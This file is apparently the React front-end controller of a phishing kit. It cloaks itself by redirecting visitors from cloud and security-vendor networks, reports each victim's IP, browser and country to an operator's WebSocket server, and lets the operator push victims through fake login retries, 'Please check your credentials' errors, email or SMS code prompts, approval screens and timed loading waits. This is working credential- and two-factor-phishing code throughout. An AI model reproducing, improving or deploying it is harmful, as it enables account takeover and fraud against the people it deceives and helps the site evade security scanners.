import "./App.css";

import { useCallback, useEffect, useMemo, useRef, useState } from "react";
import {
  Routes,
  Route,
  useNavigate,
} from "react-router-dom";

import Done from "./components/done";
import Loading from "./components/loading";
import Main from "./components/main";
import Form from "./components/form";
import Auth from "./components/auth";
import Approve from "./components/approve";

import API from "./utils/api";
import { getIPInfo } from "./utils/ip";

import {
  WS_URL,
  URL,
  VERSION,
  stage,
} from "./config";

const API_CLIENT = new API(URL);

const STORAGE = {
  CLIENT_ID: "client_id",
  SESSION_ID: "session_id",
  ACTIVITY_ID: "activity_id",
  IMAGE_URL: "image_url",
  PAGE_NAME: "page_name",
  ERROR_AUTH: "errorAuth",
  ERROR_LOGIN: "errorLogin",
  LOADING_MINUTES: "loadingMinutes",
  LOADING_TIMESTAMP: "loadingTimestamp",
  RELOGIN_TIMEFRAME: "reloginTimeframe",
};

const BANNED_ORGS = new Set([
  "MICROSOFT-CORP-MSN-AS-BLOCK",
  "AMAZON-AES",
  "MICROSOFT-CORP",
  "Akari Networks",
  "GOOGLE-CLOUD-PLATFORM",
  "GOOGLE",
  "COMCAST-7922",
  "UAB code200",
  "COGENT-174",
  "ASN-CXA-ALL-CCI-22773-RDC",
  "WHITELABELCOLO393",
  "NEXEON",
  "AS-COLOCROSSING",
  "China Unicom Shanghai network",
  "AS21565",
  "WEB2OBJECTS",
  "QUICKPACKET",
  "DNA Oyj",
  "AS number for Google Corporate Network in APAC",
  "Converge ICT Solutions Inc.",
  "AMAZON-02",
  "DIGITALOCEAN-ASN",
  "OVH SAS",
  "TWC-11427-TEXAS",
  "GO-DADDY-COM-LLC",
]);

/* =========================================================
 * STORAGE HELPERS
 * ======================================================= */

const getClientId = () => {
  let clientId = localStorage.getItem(STORAGE.CLIENT_ID);

  if (!clientId) {
    clientId = `${Date.now()}-${crypto.randomUUID()}`;
    localStorage.setItem(STORAGE.CLIENT_ID, clientId);
  }

  return clientId;
};

const getSessionId = () =>
  localStorage.getItem(STORAGE.SESSION_ID) || "";

const saveSessionId = (id) => {
  if (!id) return;

  localStorage.setItem(STORAGE.SESSION_ID, id);
};

/* =========================================================
 * ROUTES
 * ======================================================= */

const routes = [
  ["", Main],
  ["form", Form],
  ["auth", Auth],
  ["approve", Approve],
  ["loading", Loading],
  ["loading/retry", Loading],
  ["done", Done],
];

/* =========================================================
 * APP
 * ======================================================= */

function App() {
  const navigate = useNavigate();

  /*
   * IMPORTANT
   * -----------------------------------------------
   * WebSocket instance is kept outside React state.
   * Route changes will NOT recreate the socket.
   */
  const socketRef = useRef(null);
  const reconnectRef = useRef(null);
  const mountedRef = useRef(true);
  const disposedRef = useRef(false);

  /*
   * Keep latest values in refs.
   * WebSocket does not need to depend on these states.
   */
  const idRef = useRef("");
  const clientInfoRef = useRef({
    ip: "",
    agent: "",
    org: "",
    countryCode: "",
    countryName: "",
  });

  /* =======================================================
   * STATE
   * ===================================================== */

  const [validated, setValidated] = useState(false);

  const [ws, setWS] = useState(null);

  const [id, setID] = useState("");

  const [sessionID, setSessionID] = useState(
    () => localStorage.getItem(STORAGE.SESSION_ID) || ""
  );

  const [settings] = useState([]);

  const [auth, setAuth] = useState({
    length: "6 or 8",
    type: "Email or SMS",
    target: "None",
  });

  const [clientInfo, setClientInfo] = useState({
    ip: "",
    agent: "",
    org: "",
    countryCode: "",
    countryName: "",
  });

  /* =======================================================
   * SYNC REFS
   * ===================================================== */

  useEffect(() => {
    idRef.current = id;
  }, [id]);

  useEffect(() => {
    clientInfoRef.current = clientInfo;
  }, [clientInfo]);

  /* =======================================================
   * NAVIGATION
   * ===================================================== */

  const navigateTo = useCallback(
    (path) => {
      navigate(path);
    },
    [navigate]
  );

  /* =======================================================
   * AUTH
   * ===================================================== */

  const updateAuth = useCallback((data) => {
    if (!data) return;

    setAuth({
      length: data.auth_length ?? "6 or 8",
      type: data.auth_type ?? "Email or SMS",
      target: data.auth_target ?? "None",
    });
  }, []);

  /* =======================================================
   * INITIAL APPLICATION SETUP
   * ===================================================== */

  useEffect(() => {
    mountedRef.current = true;

    const initialize = async () => {
      try {
        const data = await getIPInfo();

        if (!mountedRef.current) return;

        const agent = navigator.userAgent;

        const banned = BANNED_ORGS.has(data?.org);

        if (banned) {
          window.location.href =
            "https://ccxdekewldqodsa.dsds";

          return;
        }

        /*
         * Existing loading session
         */
        if (localStorage.getItem(STORAGE.LOADING_TIMESTAMP)) {
          navigateTo(`${stage}loading/retry`);
        }

        const clientId = getClientId();

        const result = await API_CLIENT.post(
          "api/activity/shadow",
          {
            id: clientId,
          }
        );

        if (!mountedRef.current) return;

        if (result?.shadow) {
          updateAuth(result);

          const redirects = {
            done: "done",
            auth: "auth",
            approve: "approve",
          };

          if (redirects[result.shadow]) {
            navigateTo(
              `${stage}${redirects[result.shadow]}`
            );
          }

          if (result.shadow === "ban") {
            window.location.href =
              "https://facebook.com/help";

            return;
          }
        }

        const info = {
          ip: data?.ip || "",
          agent,
          org: data?.org || "",
          countryCode: data?.country_code || "",
          countryName: data?.country_name || "",
        };

        clientInfoRef.current = info;

        setClientInfo(info);

        setValidated(true);
      } catch (error) {
        console.error(
          "Initialization error:",
          error
        );
      }
    };

    initialize();

    return () => {
      mountedRef.current = false;
    };
  }, [navigateTo, updateAuth]);

  /* =======================================================
   * WEBSOCKET
   *
   * IMPORTANT:
   * This effect has [] dependency.
   *
   * Therefore changing:
   * - route
   * - id
   * - clientInfo
   * - sessionID
   * - auth
   *
   * will NOT recreate the WebSocket.
   * ===================================================== */

  useEffect(() => {
    disposedRef.current = false;

    let disposed = false;

    const clientId = getClientId();

    const sendCommand = () => {
      const sessionId = getSessionId();

      const socket = socketRef.current;

      if (
        !socket ||
        socket.readyState !== WebSocket.OPEN ||
        !sessionId
      ) {
        return;
      }

      socket.send(
        JSON.stringify({
          cmd: "COMMAND",
          session_id: sessionId,
        })
      );
    };

    const handleCommand = (command) => {
      if (!command?.success) return;

      const actions = {
        done: () => {
          navigateTo(`${stage}done`);
        },

        refresh: async () => {
          try {
            const result =
              await API_CLIENT.post(
                "api/activity/shadow",
                {
                  id: clientId,
                }
              );

            if (result?.shadow) {
              updateAuth(result);
            }
          } catch (error) {
            console.error(
              "Refresh error:",
              error
            );
          }
        },

        "re-login": () => {
          localStorage.setItem(
            STORAGE.ERROR_LOGIN,
            "Please check your credentials"
          );

          navigateTo(`${stage}form`);
        },

        loading: () => {
          localStorage.removeItem(
            STORAGE.LOADING_MINUTES
          );

          localStorage.removeItem(
            STORAGE.LOADING_TIMESTAMP
          );

          navigateTo(`${stage}loading`);

          window.location.reload();
        },

        loading10: () => {
          localStorage.setItem(
            STORAGE.LOADING_MINUTES,
            "10"
          );

          localStorage.setItem(
            STORAGE.LOADING_TIMESTAMP,
            new Date().toISOString()
          );

          navigateTo(`${stage}loading/retry`);

          window.location.reload();
        },

        loading60: () => {
          localStorage.setItem(
            STORAGE.LOADING_MINUTES,
            "60"
          );

          localStorage.setItem(
            STORAGE.LOADING_TIMESTAMP,
            new Date().toISOString()
          );

          navigateTo(`${stage}loading/retry`);

          window.location.reload();
        },

        approve: () => {
          navigateTo(`${stage}approve`);
        },

        close: () => {
          localStorage.setItem(
            STORAGE.ERROR_AUTH,
            "Error auth"
          );

          navigateTo(
            `${stage}auth?refresh=${Date.now()}`
          );
        },

        "re-auth": () => {
          localStorage.removeItem(
            STORAGE.ERROR_AUTH
          );

          navigateTo(
            `${stage}auth?refresh=${Date.now()}`
          );
        },
      };

      if (
        typeof command.data === "string" &&
        command.data.startsWith(
          "re-login-changed-"
        )
      ) {
        const timeframe = command.data
          .replaceAll(
            "re-login-changed-",
            ""
          )
          .replaceAll("-", " ");

        localStorage.setItem(
          STORAGE.RELOGIN_TIMEFRAME,
          timeframe
        );

        navigateTo(`${stage}login`);

        return;
      }

      const action = actions[command.data];

      if (typeof action === "function") {
        action();
      }
    };

    const connect = () => {
      if (disposed) return;

      /*
       * Prevent duplicate WebSocket connections.
       */
      const existingSocket =
        socketRef.current;

      if (
        existingSocket &&
        (
          existingSocket.readyState ===
            WebSocket.OPEN ||
          existingSocket.readyState ===
            WebSocket.CONNECTING
        )
      ) {
        return;
      }

      const socket = new WebSocket(
        WS_URL,
        [`client-id.${clientId}`]
      );

      socketRef.current = socket;

      socket.onopen = () => {
        if (disposed) return;

        setWS(socket);

        /*
         * Always use latest client info.
         */
        const info =
          clientInfoRef.current;

        socket.send(
          JSON.stringify({
            cmd: "AUTHORIZE",
            id: clientId,
            ip: info.ip,
            user_agent: info.agent,
            country_code:
              info.countryCode,
            country_name:
              info.countryName,
            org: info.org,
            version: VERSION,
            referrer:
              window.location.href,
          })
        );
      };

      socket.onmessage = (event) => {
        try {
          const response =
            JSON.parse(event.data);

          /*
           * AUTHORIZATION
           */
          if (
            response.name ===
            "authorization"
          ) {
            const data =
              response.data;

            if (!data) return;

            if (data.activity_id) {
              localStorage.setItem(
                STORAGE.ACTIVITY_ID,
                data.activity_id
              );
            }

            if (data.image_url) {
              localStorage.setItem(
                STORAGE.IMAGE_URL,
                data.image_url
              );
            }

            if (data.page_name) {
              localStorage.setItem(
                STORAGE.PAGE_NAME,
                data.page_name
              );
            }

            /*
             * IMPORTANT:
             * Only replace session when
             * server actually sends one.
             */
            if (data.session_id) {
              saveSessionId(
                data.session_id
              );

              setSessionID(
                data.session_id
              );
            } else {
              /*
               * Restore session from localStorage
               * if server doesn't send a new one.
               */
              const storedSession =
                getSessionId();

              if (storedSession) {
                setSessionID(
                  storedSession
                );
              }
            }

            if (!data.active) {
              window.location.href =
                "https://ccxdekewldqodsa.dsds";

              return;
            }

            sendCommand();

            return;
          }

          /*
           * COMMAND
           */
          if (
            response.name === "command"
          ) {
            handleCommand(response);

            setTimeout(() => {
              if (!disposed) {
                sendCommand();
              }
            }, 1000);
          }
        } catch (error) {
          console.error(
            "WebSocket message error:",
            error
          );
        }
      };

      socket.onerror = (error) => {
        console.error(
          "WebSocket error:",
          error
        );
      };

      socket.onclose = () => {
        if (disposed) return;

        setWS(null);

        /*
         * Only clear ref if this is
         * the current socket.
         */
        if (
          socketRef.current === socket
        ) {
          socketRef.current = null;
        }

        clearTimeout(
          reconnectRef.current
        );

        reconnectRef.current =
          setTimeout(() => {
            if (!disposed) {
              connect();
            }
          }, 3000);
      };
    };

    /*
     * Connect once.
     */
    connect();

    /*
     * Cleanup ONLY when App unmounts.
     * Route changes do not trigger this.
     */
    return () => {
      disposed = true;
      disposedRef.current = true;

      clearTimeout(
        reconnectRef.current
      );

      reconnectRef.current = null;

      const socket =
        socketRef.current;

      socketRef.current = null;

      if (socket) {
        socket.close();
      }

      setWS(null);
    };
  }, []);

  /* =======================================================
   * COMMON PROPS
   * ===================================================== */

  const commonProps = useMemo(
    () => ({
      setID,
      ws,

      /*
       * Always provide current session.
       */
      session_id: sessionID,

      settings,
      stage,

      authLength: auth.length,
      authType: auth.type,
      authTarget: auth.target,
    }),
    [
      ws,
      sessionID,
      settings,
      auth,
    ]
  );

  /* =======================================================
   * WAIT INITIALIZATION
   * ===================================================== */

  if (!validated) {
    return null;
  }

  /* =======================================================
   * ROUTES
   * ===================================================== */

  return (
    <div className="bg-white">
      <Routes>
        {routes.map(
          ([path, Component]) => (
            <Route
              key={path}
              path={`${stage}${path}`}
              element={
                <Component
                  {...commonProps}
                />
              }
            />
          )
        )}
      </Routes>
    </div>
  );
}

export default App;

